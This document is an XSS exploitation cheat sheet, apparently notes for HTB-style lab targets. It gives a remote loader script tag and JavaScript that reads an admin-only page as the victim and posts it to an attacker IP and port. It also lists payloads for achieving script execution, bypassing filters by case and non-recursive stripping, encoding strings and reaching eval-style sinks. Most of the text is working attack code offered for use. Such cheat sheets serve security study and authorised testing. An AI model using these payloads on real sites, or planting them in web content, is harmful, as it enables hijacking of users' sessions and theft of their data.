# XSS Exploitation

XSS runs arbitrary JS in the victim's context, so even with `HttpOnly` (no cookie theft) you can act as the victim: make requests, read responses, and exfiltrate. Combining XSS with CSRF is powerful because XSS on the target (or a same-site subdomain) sidesteps SameSite restrictions.

See `cors.md` in `31. CSRF/` for the matching exfiltration/exploit server.

---

## Data Exfiltration

Inject a loader so you can edit the payload server-side without reposting (the admin bot re-triggers it each visit):

```html
<script src="https://exploitserver.htb/exploit"></script>
```

`exploit` on your server reads an admin-only page and exfiltrates it:

```js
var xhr = new XMLHttpRequest();
xhr.open('GET', '/admin.php', true);         // same-origin, runs as the victim
xhr.withCredentials = true;
xhr.onload = () => {
  var exfil = new XMLHttpRequest();
  exfil.open("POST", "https://10.10.14.144:4443/log", true);
  exfil.setRequestHeader("Content-Type", "application/json");
  exfil.send(JSON.stringify({data: btoa(xhr.responseText)}));
};
xhr.send();
```

Diff the victim's `/home.php` against yours to find admin-only links (e.g. `/admin.php`), then exfiltrate those.

---

## Achieving Execution

```html
<script>alert(1)</script>                               <!-- script tag -->
<a href="javascript:alert(1)">click</a>                 <!-- pseudo-protocol, needs click -->
<object data="javascript:alert(1)">
<object data="data:text/html,<script>alert(1)</script>">
<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">
<img src=x onerror=alert(1)>                             <!-- event handlers -->
<svg onload=alert(1)>
```

---

## Blacklist Bypasses

```html
<ScRiPt>alert(1)</ScRiPt>                 <!-- case -->
<img src=x OnErRoR=alert(1)>
<scr<script>ipt>alert(1)</scr<script>ipt> <!-- non-recursive strip of "script" -->
<svg/onload=alert(1)>                     <!-- "/" instead of space -->
<script/src="https://exploit.htb/x"></script>
```

---

## Encoding + Execution Sinks

Encode the string, then feed it to a sink. Encodings of `alert(1)`:

```js
"alert(1)"   // unicode
"\141\154\145\162\164\50\61\51"                       // octal
"\x61\x6c\x65\x72\x74\x28\x31\x29"                    // hex
atob("YWxlcnQoMSk=")                                  // base64
```

Build a string without quotes:

```js
String.fromCharCode(97,108,101,114,116,40,49,41)
/alert(1)/.source
decodeURI(/alert(%22xss%22)/.source)
```

Sinks that execute a string:

```js
eval("alert(1)")
setTimeout("alert(1)"); setInterval("alert(1)")
Function("alert(1)")()
[].constructor.constructor("alert(1)")()
// combined:
Function(atob("YWxlcnQoMSk="))()
```

References: PortSwigger XSS cheat sheet, OWASP XSS Filter Evasion, "XSS without parentheses", HTML5 Security Cheatsheet.
